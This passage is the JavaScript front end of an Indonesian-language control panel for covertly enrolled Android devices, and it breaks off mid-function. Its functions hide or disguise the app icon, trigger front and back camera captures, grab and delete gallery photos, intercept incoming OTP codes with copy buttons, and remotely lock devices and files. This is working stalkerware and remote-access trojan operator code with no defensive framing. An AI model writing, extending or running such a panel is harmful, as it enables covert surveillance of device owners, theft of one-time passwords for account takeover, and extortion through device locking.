const API = '';
let allDevices = [];
let logs = [];

/* ===== UTILITY ===== */
function toast(msg, type = 'success') {
  if (localStorage.getItem('showToasts') === 'false') return;
  const el = document.createElement('div');
  el.className = `toast toast-${type}`;
  el.textContent = msg;
  document.getElementById('toastContainer').appendChild(el);
  setTimeout(() => el.remove(), 3500);
}

function fmt(iso) {
  if (!iso) return '—';
  return new Date(iso).toLocaleString('id-ID', { hour: '2-digit', minute: '2-digit' });
}

function shortId(id) {
  if (!id) return '—';
  return id.length > 16 ? id.slice(0, 8) + '…' + id.slice(-4) : id;
}

function addLog(msg, type = 'info') {
  const time = new Date().toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit', second: '2-digit' });
  logs.unshift({ time, msg, type });
  renderLogs();
}

async function api(path, body = null) {
  const opts = {
    method: body ? 'POST' : 'GET',
    headers: { 'Content-Type': 'application/json' },
  };
  if (body) opts.body = JSON.stringify(body);
  const res = await fetch(API + path, opts);
  if (!res.ok) throw new Error('Gagal');
  return res.json();
}

/* ===== TABS ===== */
document.querySelectorAll('.nav-item').forEach(item => {
  item.addEventListener('click', e => {
    e.preventDefault();
    document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
    document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
    item.classList.add('active');
    document.getElementById('tab-' + item.dataset.tab).classList.add('active');
    refreshDevicePickers();
  });
});

/* ===== DEVICES ===== */
async function loadDevices() {
  const list = document.getElementById('deviceList');
  try {
    const data = await api('/api/devices');
    allDevices = data;
    renderDevices(data);
    updateStats(data);
    document.getElementById('deviceCount').textContent = data.length + ' terdaftar';
    refreshDevicePickers();
    document.querySelector('#connStatus .status-dot').className = 'status-dot online';
    document.querySelector('#connStatus span:last-child').textContent = 'Terhubung';
  } catch (e) {
    list.innerHTML = '<div class="empty-state">Gagal memuat device. Pastikan server menyala.</div>';
    document.querySelector('#connStatus .status-dot').className = 'status-dot offline';
    document.querySelector('#connStatus span:last-child').textContent = 'Putus';
  }
}

function renderDevices(devices) {
  const list = document.getElementById('deviceList');
  if (!devices.length) {
    list.innerHTML = '<div class="empty-state">Belum ada device terdaftar</div>';
    return;
  }

  list.innerHTML = devices.map(d => {
    const locked = d.isLocked;
    const initial = (d.name || '?')[0].toUpperCase();
    const color = locked ? '#ef4444' : '#22c55e';
    const stealth = d.stealth;
    const bat = d.battery >= 0 ? d.battery + '%' : '';
    const warn = d.inactive ? '⚠️' : '';
    const hbTime = d.lastHeartbeat ? fmt(d.lastHeartbeat) : fmt(d.lastSeen);

    return `
      <div class="device-card">
        <div class="dv-avatar" style="background:${color}">${initial}</div>
        <div class="dv-body">
          <div class="dv-name">${d.name} ${warn}</div>
          <span class="dv-id">${shortId(d.deviceId)}</span>
        </div>
        <div class="dv-meta">
          <span class="dv-badge ${locked ? 'locked' : 'unlocked'}">
            <span class="dot"></span>
            ${locked ? 'Terkunci' : 'Terbuka'}
          </span>
          ${stealth ? '<span class="dv-badge stealth"><span class="dot"></span>Stealth</span>' : ''}
          <span class="dv-time">${hbTime}</span>
          ${bat ? '<span class="dv-bat">' + bat + '</span>' : ''}
          <button class="btn-sm ${locked ? 'success' : 'danger'}"
            onclick="${locked ? "unlock('" + d.deviceId + "')" : "openLockModal('" + d.deviceId + "')"}">
            ${locked ? '🔓 Buka' : '🔒 Kunci'}
          </button>
        </div>
      </div>`;
  }).join('');
}

function filterDevices() {
  const q = document.getElementById('searchInput').value.toLowerCase();
  const filtered = allDevices.filter(d =>
    (d.name || '').toLowerCase().includes(q) ||
    (d.deviceId || '').toLowerCase().includes(q)
  );
  renderDevices(filtered);
}

function updateStats(devices) {
  const total = devices.length;
  const locked = devices.filter(d => d.isLocked).length;
  const stealth = devices.filter(d => d.stealth).length;
  document.getElementById('totalDevices').textContent = total;
  document.getElementById('lockedCount').textContent = locked;
  document.getElementById('unlockedCount').textContent = total - locked;
  document.getElementById('stealthCount').textContent = stealth;
}

function refreshDevicePickers() {
  ['stealthDevice', 'heartbeatDevice', 'blockDevice', 'cameraDevice', 'otpDevice', 'fileLockDevice', 'extractDevice', 'liveDevice', 'voiceDevice', 'spyDevice'].forEach(id => {
    const sel = document.getElementById(id);
    if (!sel) return;
    const current = sel.value;
    sel.innerHTML = '<option value="">Pilih device...</option>' +
      allDevices.map(d =>
        '<option value="' + d.deviceId + '"' + (d.deviceId === current ? ' selected' : '') + '>' +
        d.name + ' (' + shortId(d.deviceId) + ')</option>'
      ).join('');
    if (current) sel.value = current;
  });
}

/* ===== STEALTH ===== */
function loadStealthState() {
  const id = document.getElementById('stealthDevice').value;
  const toggle = document.getElementById('stealthToggle');
  const status = document.getElementById('stealthStatus');

  if (!id) {
    toggle.checked = false;
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    return;
  }

  const device = allDevices.find(d => d.deviceId === id);
  toggle.checked = device?.stealth || false;
  status.innerHTML = '<span class="status-indicator"></span> ' +
    (device?.stealth ? '🕵️ Stealth aktif' : 'Ikon terlihat normal');

  document.querySelectorAll('.icon-option').forEach(el => {
    el.classList.toggle('active', el.dataset.icon === (device?.currentIcon || 'default'));
  });
}

async function toggleStealth() {
  const id = document.getElementById('stealthDevice').value;
  if (!id) {
    toast('Pilih device dulu', 'error');
    document.getElementById('stealthToggle').checked = false;
    return;
  }
  const enabled = document.getElementById('stealthToggle').checked;
  try {
    await api('/api/stealth', { deviceId: id, enabled });
    toast('Stealth ' + (enabled ? 'ON' : 'OFF'));
    addLog('Device <strong>' + id + '</strong> stealth ' + (enabled ? 'ON' : 'OFF'), 'lock');
    loadDevices();
    loadStealthState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function changeIcon(icon) {
  const id = document.getElementById('stealthDevice').value;
  if (!id) { toast('Pilih device dulu', 'error'); return; }
  try {
    await api('/api/change-icon', { deviceId: id, icon });
    addLog('🎨 Ganti icon ke <strong>' + icon + '</strong> di ' + id, 'info');
    toast('Icon diganti ke ' + icon);
    document.querySelectorAll('.icon-option').forEach(el => {
      el.classList.toggle('active', el.dataset.icon === icon);
    });
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

/* ===== HEARTBEAT ===== */
function loadHBState() {
  const id = document.getElementById('heartbeatDevice').value;
  const status = document.getElementById('heartbeatStatus');

  if (!id) {
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    return;
  }

  const device = allDevices.find(d => d.deviceId === id);
  document.getElementById('hbInterval').value = device?.heartbeatInterval || 1;
  document.getElementById('hbTimeout').value = Math.round((device?.watchdogTimeout || 300) / 60) || 5;
  document.getElementById('batteryThreshold').value = device?.batteryThreshold || 0;
  const last = device?.lastHeartbeat ? fmt(device.lastHeartbeat) : '—';
  const active = device?.heartbeatInterval;
  status.innerHTML = '<span class="status-indicator"></span> ' +
    (active ? 'Aktif (interval ' + device.heartbeatInterval + 'm) — Terakhir: ' + last : 'Tidak aktif');
}

async function applyHeartbeat() {
  const id = document.getElementById('heartbeatDevice').value;
  if (!id) {
    toast('Pilih device', 'error');
    return;
  }
  const interval = parseInt(document.getElementById('hbInterval').value) || 1;
  const timeout = parseInt(document.getElementById('hbTimeout').value) || 5;
  const battery = parseInt(document.getElementById('batteryThreshold').value) || 0;
  try {
    await api('/api/heartbeat-config', { deviceId: id, interval, timeout });
    if (battery >= 0) {
      await api('/api/battery-threshold', { deviceId: id, threshold: battery });
    }
    toast('Config diterapkan');
    addLog('<strong>' + id + '</strong> heartbeat ' + interval + 'm / timeout ' + timeout + 'm / battery ' + battery + '%', 'info');
    loadDevices();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

/* ===== BLOCK ===== */
async function loadBlockState() {
  const id = document.getElementById('blockDevice').value;
  const sitesList = document.getElementById('blockedSitesList');
  const appsList = document.getElementById('blockedAppsList');

  if (!id) {
    sitesList.innerHTML = '<span class="empty-tag">Pilih device</span>';
    appsList.innerHTML = '<span class="empty-tag">Pilih device</span>';
    return;
  }

  try {
    const data = await api('/api/device/' + id);
    const sites = data.blockedWebsites || [];
    const apps = data.blockedApps || [];

    sitesList.innerHTML = sites.length
      ? sites.map(s => '<span class="tag">' + s +
          '<button class="tag-del" onclick="unblockSite(\'' + s + '\')">&times;</button></span>').join('')
      : '<span class="empty-tag">Tidak ada</span>';

    appsList.innerHTML = apps.length
      ? apps.map(a => '<span class="tag">' + a +
          '<button class="tag-del" onclick="unblockApp(\'' + a + '\')">&times;</button></span>').join('')
      : '<span class="empty-tag">Tidak ada</span>';
  } catch (e) {
    sitesList.innerHTML = '<span class="empty-tag">Error memuat data</span>';
    appsList.innerHTML = '<span class="empty-tag">Error memuat data</span>';
  }
}

async function blockSite() {
  const id = document.getElementById('blockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const url = document.getElementById('blockSiteInput').value.trim();
  if (!url) { toast('Masukkan URL', 'error'); return; }
  try {
    await api('/api/block-site', { deviceId: id, url });
    toast('Block ' + url);
    addLog('Block site <strong>' + url + '</strong> di ' + id, 'lock');
    document.getElementById('blockSiteInput').value = '';
    loadBlockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function unblockSite(url) {
  const id = document.getElementById('blockDevice').value;
  try {
    await api('/api/unblock-site', { deviceId: id, url });
    toast('Unblock ' + url);
    loadBlockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function blockApp() {
  const id = document.getElementById('blockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const pkg = document.getElementById('blockAppInput').value.trim();
  if (!pkg) { toast('Masukkan package name', 'error'); return; }
  try {
    await api('/api/block-app', { deviceId: id, pkg });
    toast('Block ' + pkg);
    addLog('Block app <strong>' + pkg + '</strong> di ' + id, 'lock');
    document.getElementById('blockAppInput').value = '';
    loadBlockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function unblockApp(pkg) {
  const id = document.getElementById('blockDevice').value;
  try {
    await api('/api/unblock-app', { deviceId: id, pkg });
    toast('Unblock ' + pkg);
    loadBlockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

/* ===== CAMERA ===== */
async function capturePhoto(facing) {
  const id = document.getElementById('cameraDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const cmd = facing === 'front' ? 'CAPTURE_FRONT' : 'CAPTURE_BACK';
  document.getElementById('cameraStatus').innerHTML = '<span class="status-indicator"></span> Mengirim perintah ' + cmd + '...';
  try {
    await api('/api/camera-capture', { deviceId: id, camera: facing });
    addLog('📸 ' + cmd + ' di <strong>' + id + '</strong>', 'info');
    toast('Perintah kamera terkirim');
    document.getElementById('cameraStatus').innerHTML = '<span class="status-indicator"></span> Perintah terkirim, refresh dalam 3 detik...';
    setTimeout(() => { loadPhotos(); }, 3000);
  } catch (e) {
    document.getElementById('cameraStatus').innerHTML = '<span class="status-indicator"></span> Gagal: ' + e.message;
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadPhotos() {
  const id = document.getElementById('cameraDevice').value;
  const grid = document.getElementById('photoGrid');
  const status = document.getElementById('cameraStatus');
  if (!id) {
    grid.innerHTML = '<div class="empty-state">Pilih device</div>';
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    return;
  }
  status.innerHTML = '<span class="status-indicator"></span> Memuat foto...';
  try {
    const photos = await api('/api/photos/' + id);
    if (!photos.length) {
      grid.innerHTML = '<div class="empty-state">Belum ada foto untuk device ini</div>';
    } else {
      grid.innerHTML = photos.map(p => {
        const cam = p.camera === 'front' ? 'Depan' : 'Belakang';
        return '<div class="photo-card">' +
          '<img src="' + p.url + '" alt="Photo" loading="lazy" onclick="window.open(\'' + p.url + '\')">' +
          '<div class="photo-meta">' +
          '<span class="photo-camera">📷 Kamera ' + cam + '</span>' +
          '<span class="photo-time">' + fmt(p.timestamp) + '</span>' +
          '</div></div>';
      }).join('');
    }
    status.innerHTML = '<span class="status-indicator"></span> ' + photos.length + ' foto';
  } catch (e) {
    grid.innerHTML = '<div class="empty-state">Gagal memuat foto: ' + e.message + '</div>';
    status.innerHTML = '<span class="status-indicator"></span> Gagal memuat';
  }
}

/* ===== GALLERY ===== */
async function grabGallery() {
  const id = document.getElementById('cameraDevice').value;
  if (!id) { toast('Pilih device di bagian Camera', 'error'); return; }
  const limit = parseInt(document.getElementById('galleryLimit').value) || 20;
  document.getElementById('galleryStatus').innerHTML = '<span class="status-indicator"></span> Mengirim perintah grab (' + limit + ' foto)...';
  try {
    await api('/api/grab-gallery', { deviceId: id, limit });
    addLog('🖼️ Gallery grab (' + limit + ') di <strong>' + id + '</strong>', 'info');
    toast('Perintah gallery grab terkirim');
    document.getElementById('galleryStatus').innerHTML = '<span class="status-indicator"></span> Perintah terkirim, refresh dalam 5 detik...';
    setTimeout(() => { loadGallery(); }, 5000);
  } catch (e) {
    document.getElementById('galleryStatus').innerHTML = '<span class="status-indicator"></span> Gagal: ' + e.message;
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadGallery() {
  const id = document.getElementById('cameraDevice').value;
  const grid = document.getElementById('galleryGrid');
  const status = document.getElementById('galleryStatus');
  if (!id) { grid.innerHTML = ''; return; }
  status.innerHTML = '<span class="status-indicator"></span> Memuat gallery...';
  try {
    const photos = await api('/api/gallery/' + id);
    if (!photos.length) {
      grid.innerHTML = '<div class="empty-state">Belum ada foto gallery</div>';
    } else {
      grid.innerHTML = photos.map(p => {
        return '<div class="photo-card">' +
          '<img src="' + p.url + '" alt="Gallery" loading="lazy" onclick="window.open(\'' + p.url + '\')">' +
          '<div class="photo-meta">' +
          '<span class="photo-camera">🖼️ Foto #' + (p.index + 1) + '</span>' +
          '<span class="photo-time">' + fmt(p.timestamp) + '</span>' +
          '</div>' +
          (p.mediaStoreId ? '<div class="photo-actions"><button class="btn-sm danger" onclick="deleteGalleryPhoto(' + p.mediaStoreId + ')">🗑️ Hapus dari Device</button></div>' : '') +
          '</div>';
      }).join('');
    }
    status.innerHTML = '<span class="status-indicator"></span> ' + photos.length + ' foto gallery';
  } catch (e) {
    grid.innerHTML = '<div class="empty-state">Gagal memuat gallery: ' + e.message + '</div>';
    status.innerHTML = '<span class="status-indicator"></span> Gagal memuat';
  }
}

/* ===== OTP ===== */
function loadOtpState() {
  const id = document.getElementById('otpDevice').value;
  const toggle = document.getElementById('otpToggle');
  const status = document.getElementById('otpStatus');

  if (!id) {
    toggle.checked = false;
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    return;
  }

  const device = allDevices.find(d => d.deviceId === id);
  toggle.checked = device?.otpCaptureActive || false;
  status.innerHTML = '<span class="status-indicator"></span> ' +
    (device?.otpCaptureActive ? '🔑 OTP Capture aktif' : 'OTP Capture tidak aktif');

  loadOtpList();
}

async function toggleOtp() {
  const id = document.getElementById('otpDevice').value;
  if (!id) {
    toast('Pilih device dulu', 'error');
    document.getElementById('otpToggle').checked = false;
    return;
  }
  const enabled = document.getElementById('otpToggle').checked;
  try {
    await api('/api/otp-capture', { deviceId: id, enabled });
    toast('OTP Capture ' + (enabled ? 'ON' : 'OFF'));
    addLog('🔑 OTP Capture ' + (enabled ? 'ON' : 'OFF') + ' di <strong>' + id + '</strong>', 'info');
    loadDevices();
    loadOtpState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadOtpList() {
  const id = document.getElementById('otpDevice').value;
  const body = document.getElementById('otpBody');
  const count = document.getElementById('otpCount');
  if (!id) {
    body.innerHTML = '<tr><td colspan="4" class="empty-state">Pilih device</td></tr>';
    count.textContent = '0 kode ditangkap';
    return;
  }
  try {
    const otps = await api('/api/otp/' + id);
    count.textContent = otps.length + ' kode ditangkap';
    if (!otps.length) {
      body.innerHTML = '<tr><td colspan="4" class="empty-state">Belum ada kode OTP ditangkap</td></tr>';
    } else {
      body.innerHTML = otps.map(o => {
        const pkg = (o.app || '').replace('com.', '').split('.').pop() || o.app;
        return '<tr>' +
          '<td class="otp-time">' + fmt(o.timestamp) + '</td>' +
          '<td><span class="otp-code" onclick="copyOtp(this)" title="Klik untuk copy">' + o.otp + '</span></td>' +
          '<td class="otp-sender">' + (o.sender || '—') + '</td>' +
          '<td class="otp-app" title="' + (o.app || '') + '">' + pkg + '</td>' +
          '</tr>';
      }).join('');
    }
  } catch (e) {
    body.innerHTML = '<tr><td colspan="4" class="empty-state">Gagal memuat OTP</td></tr>';
    count.textContent = '0 kode ditangkap';
  }
}

function copyOtp(el) {
  const code = el.textContent;
  navigator.clipboard.writeText(code).then(() => {
    toast('OTP copied: ' + code);
  }).catch(() => {
    const ta = document.createElement('textarea');
    ta.value = code;
    document.body.appendChild(ta);
    ta.select();
    document.execCommand('copy');
    ta.remove();
    toast('OTP copied: ' + code);
  });
}

async function deleteGalleryPhoto(mediaStoreId) {
  const id = document.getElementById('cameraDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  if (!confirm('Hapus foto ini dari device? Tindakan ini tidak bisa dibatalkan.')) return;
  try {
    await api('/api/delete-photo', { deviceId: id, mediaStoreId });
    addLog('🗑️ Hapus foto MSID:' + mediaStoreId + ' dari <strong>' + id + '</strong>', 'lock');
    toast('Perintah hapus terkirim');
    setTimeout(() => { loadGallery(); }, 1500);
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

/* ===== LOCK / UNLOCK ===== */
let pendingId = null;
let pendingAction = null;

function openLockModal(deviceId) {
  pendingId = deviceId;
  pendingAction = 'lock';
  document.getElementById('modalTitle').textContent = 'Kunci Device';
  document.getElementById('modalOverlay').style.display = 'flex';
  document.getElementById('modalPassword').value = localStorage.getItem('defaultPassword') || '1234';
  setTimeout(() => document.getElementById('modalPassword').focus(), 100);
}

function openLockAllModal() {
  pendingId = null;
  pendingAction = 'lockAll';
  document.getElementById('modalTitle').textContent = 'Kunci Semua Device';
  document.getElementById('modalOverlay').style.display = 'flex';
  document.getElementById('modalPassword').value = localStorage.getItem('defaultPassword') || '1234';
  setTimeout(() => document.getElementById('modalPassword').focus(), 100);
}

function closeModal() {
  document.getElementById('modalOverlay').style.display = 'none';
  pendingId = null;
  pendingAction = null;
}

function confirmModal() {
  const pw = document.getElementById('modalPassword').value || '1234';
  if (pendingAction === 'lock' && pendingId) {
    lockDevice(pendingId, pw);
  } else if (pendingAction === 'lockAll') {
    lockAllSubmit(pw);
  }
  closeModal();
}

document.getElementById('modalOverlay').addEventListener('click', e => {
  if (e.target === e.currentTarget) closeModal();
});

document.addEventListener('keydown', e => {
  if (e.key === 'Enter' && document.getElementById('modalOverlay').style.display === 'flex') {
    confirmModal();
  }
  if (e.key === 'Escape') closeModal();
});

async function lockDevice(id, pw) {
  try {
    const res = await api('/api/lock', { deviceId: id, password: pw });
    toast('🔒 ' + (res.message || 'Terkunci'));
    addLog('Device <strong>' + id + '</strong> dikunci', 'lock');
    loadDevices();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function unlock(id) {
  const pw = prompt('Password unlock:') || '';
  try {
    const res = await api('/api/unlock', { deviceId: id, password: pw });
    toast('🔓 ' + (res.message || 'Terbuka'));
    addLog('Device <strong>' + id + '</strong> dibuka', 'unlock');
    loadDevices();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function lockAllSubmit(pw) {
  try {
    const res = await api('/api/lock-all', { password: pw });
    const ok = res.results.filter(r => r.status === 'ok').length;
    toast('🔒 ' + ok + ' device terkunci');
    addLog('<strong>Lock All</strong> — ' + ok + ' device', 'lock');
    loadDevices();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

async function unlockAll() {
  const pw = prompt('Password unlock semua device:') || '';
  try {
    const res = await api('/api/unlock-all', { password: pw });
    const ok = res.results.filter(r => r.status === 'ok').length;
    toast('🔓 ' + ok + ' device dibuka');
    addLog('<strong>Unlock All</strong> — ' + ok + ' device', 'unlock');
    loadDevices();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

/* ===== LOGS ===== */
function renderLogs() {
  const container = document.getElementById('logContainer');
  if (!logs.length) {
    container.innerHTML = '<div class="empty-state">Belum ada aktivitas</div>';
    return;
  }
  container.innerHTML = logs.slice(0, 100).map(l => {
    const icon = l.type === 'lock' ? '🔒' : l.type === 'unlock' ? '🔓' : '📋';
    return '<div class="log-item"><span class="log-time">' + l.time +
      '</span><span class="log-msg">' + icon + ' ' + l.msg + '</span></div>';
  }).join('');
}

function clearLogs() {
  if (!confirm('Hapus semua log?')) return;
  logs = [];
  renderLogs();
  toast('Log dihapus', 'info');
}

/* ===== SETTINGS (localStorage) ===== */
document.getElementById('refreshInterval')?.addEventListener('change', function () {
  const val = parseInt(this.value) || 10;
  localStorage.setItem('refreshInterval', val);
  clearInterval(window._refreshTimer);
  window._refreshTimer = setInterval(loadDevices, val * 1000);
  toast('Refresh ' + val + 's', 'info');
});

document.getElementById('defaultPassword')?.addEventListener('change', function () {
  localStorage.setItem('defaultPassword', this.value);
});

document.getElementById('showToasts')?.addEventListener('change', function () {
  localStorage.setItem('showToasts', this.checked);
});

/* ===== FILE LOCK ===== */
async function loadFileLockState() {
  const id = document.getElementById('fileLockDevice').value;
  const status = document.getElementById('fileLockStatus');
  if (!id) {
    status.innerHTML = '<span class="status-indicator"></span> Pilih device';
    clearFileLockLists();
    return;
  }
  const device = allDevices.find(d => d.deviceId === id);
  status.innerHTML = '<span class="status-indicator"></span> Foto terkunci: ' + (device?.lockedPhotosCount || 0) +
    ' | App terkunci: ' + (device?.lockedAppsCount || 0) +
    ' | Folder dijaga: ' + (device?.guardedFoldersCount || 0) +
    ' | Ekstensi diblokir: ' + (device?.blockedExtCount || 0);
  try {
    const data = await api('/api/file-locks/' + id);
    renderFileLockState(data);
  } catch (e) {
    clearFileLockLists();
  }
}

function clearFileLockLists() {
  document.getElementById('guardedFoldersList').innerHTML = '<span class="empty-tag">—</span>';
  document.getElementById('blockedExtsList').innerHTML = '<span class="empty-tag">—</span>';
  document.getElementById('encryptedFilesList').innerHTML = '<span class="empty-tag">—</span>';
  document.getElementById('photoListContainer').innerHTML = '<span class="empty-tag">Pilih device</span>';
  document.getElementById('photoListStatus').textContent = '—';
  document.getElementById('fileListContainer').innerHTML = '<span class="empty-tag">Pilih device</span>';
  document.getElementById('fileListStatus').textContent = '—';
  document.getElementById('appListContainer').innerHTML = '<span class="empty-tag">Pilih device</span>';
  document.getElementById('appListStatus').textContent = '—';
  document.getElementById('appListCount').textContent = '';
}

function renderFileLockState(data) {
  const folders = data.guardedFolders || [];
  const exts = data.blockedExtensions || [];

  document.getElementById('guardedFoldersList').innerHTML = folders.length
    ? folders.map(f => '<span class="tag">' + f +
        '<button class="tag-del" onclick="unlockFolder(\'' + f + '\')">&times;</button></span>').join('')
    : '<span class="empty-tag">Tidak ada folder dijaga</span>';

  document.getElementById('blockedExtsList').innerHTML = exts.length
    ? exts.map(e => '<span class="tag">.' + e +
        '<button class="tag-del" onclick="unlockExt(\'' + e + '\')">&times;</button></span>').join('')
    : '<span class="empty-tag">Tidak ada ekstensi diblokir</span>';

  loadEncryptedFiles();
  loadAppList();
}

async function loadEncryptedFiles() {
  const id = document.getElementById('fileLockDevice').value;
  const list = document.getElementById('encryptedFilesList');
  if (!id) { list.innerHTML = '<span class="empty-tag">Pilih device</span>'; return; }
  try {
    const files = await api('/api/encrypted-files/' + id);
    list.innerHTML = files.length
      ? files.map(f => '<div class="log-item" style="font-size:11px"><span class="log-time">' + fmt(f.timestamp) +
        '</span><span class="log-msg">🔐 ' + (f.originalName || '?') + '</span></div>').join('')
      : '<span class="empty-tag">Belum ada file terenkripsi</span>';
  } catch (e) {
    list.innerHTML = '<span class="empty-tag">Error memuat</span>';
  }
}

// Gallery Lock — Photo List from Device
let cachedPhotoList = [];
let cachedLockedPhotos = [];

async function requestPhotoList() {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const status = document.getElementById('photoListStatus');
  status.textContent = 'Mengirim perintah...';
  try {
    await api('/api/request-photos', { deviceId: id });
    toast('Meminta daftar foto...');
    addLog('🖼️ Request photo list dari <strong>' + id + '</strong>', 'info');
    status.textContent = 'Perintah terkirim, refresh dalam 5 detik...';
    setTimeout(() => {
      status.textContent = 'Memuat...';
      loadPhotoList();
    }, 5000);
  } catch (e) {
    status.textContent = 'Gagal: ' + e.message;
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadPhotoList() {
  const id = document.getElementById('fileLockDevice').value;
  const container = document.getElementById('photoListContainer');
  const status = document.getElementById('photoListStatus');
  if (!id) {
    container.innerHTML = '<span class="empty-tag">Pilih device</span>';
    return;
  }
  try {
    const [photosData, fileLockData] = await Promise.all([
      api('/api/photo-list/' + id),
      api('/api/file-locks/' + id)
    ]);
    cachedPhotoList = photosData || [];
    cachedLockedPhotos = fileLockData.lockedPhotos || [];
    renderPhotoList();
    status.textContent = cachedPhotoList.length + ' foto ditemukan';
  } catch (e) {
    container.innerHTML = '<span class="empty-tag">Gagal memuat: ' + e.message + '</span>';
    status.textContent = 'Gagal';
  }
}

function renderPhotoList() {
  const container = document.getElementById('photoListContainer');
  const q = (document.getElementById('photoSearchInput').value || '').toLowerCase();
  const filtered = cachedPhotoList.filter(p =>
    (p.name || '').toLowerCase().includes(q)
  );
  if (!filtered.length) {
    container.innerHTML = '<span class="empty-tag">Tidak ada foto ditemukan</span>';
    return;
  }
  container.innerHTML = filtered.map(p => {
    const isLocked = cachedLockedPhotos.includes(p.id);
    const size = p.size ? (p.size / 1024).toFixed(0) + ' KB' : '';
    const date = p.date ? new Date(p.date * 1000).toLocaleDateString('id-ID') : '';
    return '<div class="photo-list-item">' +
      '<div class="photo-thumb" style="background:var(--card);display:flex;align-items:center;justify-content:center;font-size:16px">🖼️</div>' +
      '<div class="photo-info">' +
      '<div class="photo-name" title="' + (p.name || '') + '">' + (p.name || 'ID: ' + p.id) + '</div>' +
      '<div class="photo-meta">MSID: ' + p.id + ' | ' + size + ' | ' + date + '</div>' +
      '</div>' +
      '<button class="btn-sm ' + (isLocked ? 'success' : 'danger') + '" ' +
        'onclick="togglePhotoLock(' + p.id + ', ' + isLocked + ')">' +
        (isLocked ? '🔓 Buka' : '🔒 Kunci') +
      '</button>' +
      '</div>';
  }).join('');
}

function filterPhotoList() {
  renderPhotoList();
}

async function togglePhotoLock(mediaStoreId, currentlyLocked) {
  const id = document.getElementById('fileLockDevice').value;
  try {
    if (currentlyLocked) {
      await api('/api/unlock-photo', { deviceId: id, mediaStoreId });
      toast('Foto dibuka: ' + mediaStoreId);
      addLog('🔓 Unlock foto MSID:' + mediaStoreId, 'unlock');
    } else {
      await api('/api/lock-photo', { deviceId: id, mediaStoreId });
      toast('Fotokunci: ' + mediaStoreId);
      addLog('🔒 Lock foto MSID:' + mediaStoreId, 'lock');
    }
    cachedLockedPhotos = currentlyLocked
      ? cachedLockedPhotos.filter(id => id !== mediaStoreId)
      : [...cachedLockedPhotos, mediaStoreId];
    renderPhotoList();
    loadFileLockState();
  } catch (e) {
    toast('Gagal: ' + e.message, 'error');
  }
}

// App Lock — App List from Device
let cachedAppList = [];
let cachedLockedApps = [];

async function requestAppList() {
  const id = document.getElementById('fileLockDevice').value;
  if (!id) { toast('Pilih device', 'error'); return; }
  const status = document.getElementById('appListStatus');
  status.textContent = 'Mengirim perintah...';
  try {
    await api('/api/request-apps', { deviceId: id });
    toast('Meminta daftar aplikasi...');
    addLog('📱 Request app list dari <strong>' + id + '</strong>', 'info');
    status.textContent = 'Perintah terkirim, refresh dalam 5 detik...';
    setTimeout(() => {
      status.textContent = 'Memuat...';
      loadAppList();
    }, 5000);
  } catch (e) {
    status.textContent = 'Gagal: ' + e.message;
    toast('Gagal: ' + e.message, 'error');
  }
}

async function loadAppList() {
  const id = document.getElementById('fileLockDevice').value;
  const container = document.getElementById('appListContainer');
  const status = document.getElementById('appListStatus');
  const count = document.getElementById('appListCount');
  if (!id) {
    container.innerHTML = '<span class="empty-tag">Pilih device</span>';
    count.textContent = '';
    return;
  }
  try {
    const [appsData, fileLockData] = await Promise.all([
      api('/api/app-list/' + id),
      api('/api/file-locks/' + id)
    ]);
    cachedAppList = appsData || [];
    cachedLockedApps = fileLockData.lockedApps || [];
    renderAppList();
    status.textContent = cachedAppList.length + ' aplikasi ditemukan';
    count.textContent = cachedAppList.length + ' aplikasi terinstall — ' +
      cachedLockedApps.length + ' terkunci';
  } catch (e) {
    container.innerHTML = '<span class="empty-tag">Gagal memuat: ' + e.message + '</span>';
    status.textContent = 'Gagal';
    count.textContent = '';
  }
}

function renderAppList() {
  const container = document.getElementById('appListContainer');
  const q = (document.getElementById('appSearchInput').value || '').toLowerCase();
  const filtered = cachedAppList.filter(a =>
    (a.name || '').toLowerCase().includes(q) ||
    (a.package || '').toLowerCase().includes(q)
  );
  if (!filtered.length) {
    container.innerHTML = '<span class="empty-tag">Tidak ada aplikasi ditemukan' +
      (q ? ' untuk "' + q + '"' : '') + '</span>';
    return;
  }
  container.innerHTML = filtered.map(a => {
    const isLocked = cachedLockedApps.includes(a.package);
    const initial = (a.name || '?')[0].toUpperCase();
    return '<div class="app-list-item">' +
      '<div class="app-icon">' + initial + '</div>' +
      '<div class="app-name" title="' + (a.name || '') + '">' + (a.name || a.package) + '</div>' +
      '<div class="app-pkg" title="' + (a.package || '') + '">' + (a.package || '') + '</div>' +
      '<button class="btn-sm ' + (isLocked ? 'success' : 'danger') + '" ' +
        'onclick="toggleAppLock(\'' + a.package + '\', ' + isLocked + ')">' +
        (isLocked ? '🔓 Buka' : '🔒 Kunci') +
      '</button>' +
      '</div>';
  }).join('');
}

function filterAppList() {
  renderAppList();
}

async function toggleAppLock(pkg, currentlyLocked) {
  const id = document.getElementById('fileLockDevice').value;
